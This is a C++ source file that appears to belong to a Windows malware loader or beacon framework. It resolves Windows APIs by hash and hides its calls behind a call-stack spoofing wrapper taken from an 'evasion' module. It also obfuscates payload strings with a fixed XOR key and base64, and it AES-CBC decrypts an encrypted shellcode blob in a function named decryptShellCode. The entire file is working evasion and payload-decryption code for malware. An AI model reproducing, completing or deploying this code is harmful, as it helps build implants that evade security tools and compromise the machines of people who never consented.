#include <windows.h>
#include <wincrypt.h>
#include <bcrypt.h>
#include <stdint.h>

#include "Utils/obfuscate.h"
#include "crypto.h"
#include "crt/vector.h"
#include "crt/Mystring.h"
#include "mymemory.h"
#include "api_resolver/resolver.h"
#include "evasion/spoof/spoof_beacon.h"

static const BYTE KEY[4] = { 0x4A, 0x7B, 0x2C, 0x9D };

static PVOID EnsureModuleLoaded(DWORD moduleHash) {
    PVOID base = GetModuleBaseByHash(moduleHash, false);
    if (base) return base;

    PVOID k32 = GetModuleBaseByHash(H_KERNEL32_DLL, false);
    if (!k32) return nullptr;

    typedef HMODULE (WINAPI *pLoadLibraryW)(LPCWSTR);
    pLoadLibraryW MyLoadLibraryW =
        (pLoadLibraryW)GetExportByHash(k32, H_LOADLIBRARYW);
    if (!MyLoadLibraryW) return nullptr;

    if (moduleHash == H_CRYPT32_DLL) return (PVOID)SpoofV(MyLoadLibraryW, L"crypt32.dll");
    if (moduleHash == H_BCRYPT_DLL)  return (PVOID)SpoofV(MyLoadLibraryW, L"bcrypt.dll");
    return nullptr;
}

static BYTE* vec_data(Vector<BYTE>& v) {
    return v.empty() ? nullptr : &v[0];
}
static const BYTE* vec_data(const Vector<BYTE>& v) {
    return v.empty() ? nullptr : &v[0];
}

static Vector<BYTE> xor_bytes(const Vector<BYTE>& data) {
    Vector<BYTE> out(data.size());
    for (usize i = 0; i < data.size(); ++i) {
        out[i] = data[i] ^ KEY[i % 4];
    }
    return out;
}

MyString base64_encode(const Vector<BYTE>& data) {
    if (data.empty()) return MyString();

    PVOID crypt = EnsureModuleLoaded(H_CRYPT32_DLL);
    if (!crypt) return MyString();

    pCryptBinaryToStringA MyCryptBinaryToStringA =
        (pCryptBinaryToStringA)GetExportByHash(crypt, H_CRYPTBINARYTOSTRINGA);
    if (!MyCryptBinaryToStringA) return MyString();

    DWORD len = 0;
    if (!(BOOL)SpoofV(
            MyCryptBinaryToStringA,
            vec_data(data), (DWORD)data.size(),
            CRYPT_STRING_BASE64 | CRYPT_STRING_NOCRLF,
            nullptr, &len)) {
        return MyString();
    }

    char* buf = (char*)my_malloc(len + 1);
    if (!buf) return MyString();

    if (!(BOOL)SpoofV(
            MyCryptBinaryToStringA,
            vec_data(data), (DWORD)data.size(),
            CRYPT_STRING_BASE64 | CRYPT_STRING_NOCRLF,
            buf, &len)) {
        my_free(buf);
        return MyString();
    }

    buf[len] = '\0';
    MyString out(buf, (usize)len);
    my_free(buf);
    return out;
}

Vector<BYTE> base64_decode(const MyString& b64) {
    if (b64.empty()) return Vector<BYTE>();

    PVOID crypt = EnsureModuleLoaded(H_CRYPT32_DLL);
    if (!crypt) return Vector<BYTE>();

    pCryptStringToBinaryA MyCryptStringToBinaryA =
        (pCryptStringToBinaryA)GetExportByHash(crypt, H_CRYPTSTRINGTOBINARYA);
    if (!MyCryptStringToBinaryA) return Vector<BYTE>();

    DWORD len = 0;
    if (!(BOOL)SpoofV(
            MyCryptStringToBinaryA,
            b64.c_str(), (DWORD)b64.size(),
            CRYPT_STRING_BASE64,
            nullptr, &len, nullptr, nullptr)) {
        return Vector<BYTE>();
    }

    Vector<BYTE> out((usize)len);
    if (!(BOOL)SpoofV(
            MyCryptStringToBinaryA,
            b64.c_str(), (DWORD)b64.size(),
            CRYPT_STRING_BASE64,
            vec_data(out), &len, nullptr, nullptr)) {
        return Vector<BYTE>();
    }

    return out;
}

MyString encode_payload(const MyString& plaintext) {
    if (plaintext.empty()) return MyString();

    Vector<BYTE> bytes;
    const char* p = plaintext.c_str();
    for (usize i = 0; i < plaintext.size(); ++i)
        bytes.push_back((BYTE)p[i]);

    Vector<BYTE> xored = xor_bytes(bytes);
    return base64_encode(xored);
}

MyString decode_payload(const MyString& base64_cipher) {
    Vector<BYTE> xored = base64_decode(base64_cipher);
    if (xored.empty()) return MyString();

    Vector<BYTE> bytes = xor_bytes(xored);
    if (bytes.empty()) return MyString();

    return MyString((const char*)&bytes[0], bytes.size());
}

Vector<BYTE> aesCbcDecrypt(
    const Vector<BYTE>& key,
    const Vector<BYTE>& iv,
    const Vector<BYTE>& ciphertext)
{
    Vector<BYTE> empty;

    if (key.size() != 32 || iv.size() != 16) return empty;
    if (ciphertext.empty() || ciphertext.size() % 16 != 0) return empty;

    PVOID bcrypt = EnsureModuleLoaded(H_BCRYPT_DLL);
    if (!bcrypt) return empty;

    pBCryptOpenAlgorithmProvider  MyOpen    = (pBCryptOpenAlgorithmProvider)  GetExportByHash(bcrypt, H_BCRYPTOPENALGORITHMPROVIDER);
    pBCryptCloseAlgorithmProvider MyClose   = (pBCryptCloseAlgorithmProvider) GetExportByHash(bcrypt, H_BCRYPTCLOSEALGORITHMPROVIDER);
    pBCryptSetProperty            MySetProp = (pBCryptSetProperty)            GetExportByHash(bcrypt, H_BCRYPTSETPROPERTY);
    pBCryptGenerateSymmetricKey   MyGenKey  = (pBCryptGenerateSymmetricKey)   GetExportByHash(bcrypt, H_BCRYPTGENERATESYMMETRICKEY);
    pBCryptDestroyKey             MyDestroy = (pBCryptDestroyKey)             GetExportByHash(bcrypt, H_BCRYPTDESTROYKEY);
    pBCryptDecrypt                MyDecrypt = (pBCryptDecrypt)                GetExportByHash(bcrypt, H_BCRYPTDECRYPT);

    if (!MyOpen || !MyClose || !MySetProp || !MyGenKey || !MyDestroy || !MyDecrypt)
        return empty;

    BCRYPT_ALG_HANDLE hAlg = NULL;
    BCRYPT_KEY_HANDLE hKey = NULL;

    NTSTATUS st = (NTSTATUS)SpoofV(MyOpen, &hAlg, BCRYPT_AES_ALGORITHM, NULL, 0);
    if (st != 0) return empty;

    st = (NTSTATUS)SpoofV(MySetProp, hAlg, BCRYPT_CHAINING_MODE,
                   (PUCHAR)BCRYPT_CHAIN_MODE_CBC,
                   sizeof(BCRYPT_CHAIN_MODE_CBC), 0);
    if (st != 0) {
        (void)SpoofV(MyClose, hAlg, 0);
        return empty;
    }

    st = (NTSTATUS)SpoofV(MyGenKey, hAlg, &hKey, NULL, 0,
                  (PUCHAR)vec_data(key), (ULONG)key.size(), 0);
    if (st != 0) {
        (void)SpoofV(MyClose, hAlg, 0);
        return empty;
    }

    Vector<BYTE> ivCopy(iv);
    Vector<BYTE> result(ciphertext.size());
    ULONG cbResult = 0;

    st = (NTSTATUS)SpoofV(
        MyDecrypt,
        hKey,
        (PUCHAR)vec_data(ciphertext), (ULONG)ciphertext.size(),
        NULL,
        (PUCHAR)vec_data(ivCopy), (ULONG)ivCopy.size(),
        (PUCHAR)vec_data(result), (ULONG)result.size(),
        &cbResult, 0);

    (void)SpoofV(MyDestroy, hKey);
    (void)SpoofV(MyClose, hAlg, 0);

    if (st != 0) return empty;

    if (cbResult < result.size()) {
        Vector<BYTE> trimmed((usize)cbResult);
        for (usize i = 0; i < (usize)cbResult; ++i)
            trimmed[i] = result[i];
        return trimmed;
    }
    return result;
}

Vector<BYTE> decryptShellCode(
    const MyString& key,
    const MyString& iv,
    const MyString& blob)
{
    Vector<BYTE> DecodeKey  = base64_decode(key);
    Vector<BYTE> DecodeIV   = base64_decode(iv);
    Vector<BYTE> DecodeBlob = base64_decode(blob);

    return aesCbcDecrypt(DecodeKey, DecodeIV, DecodeBlob);
}
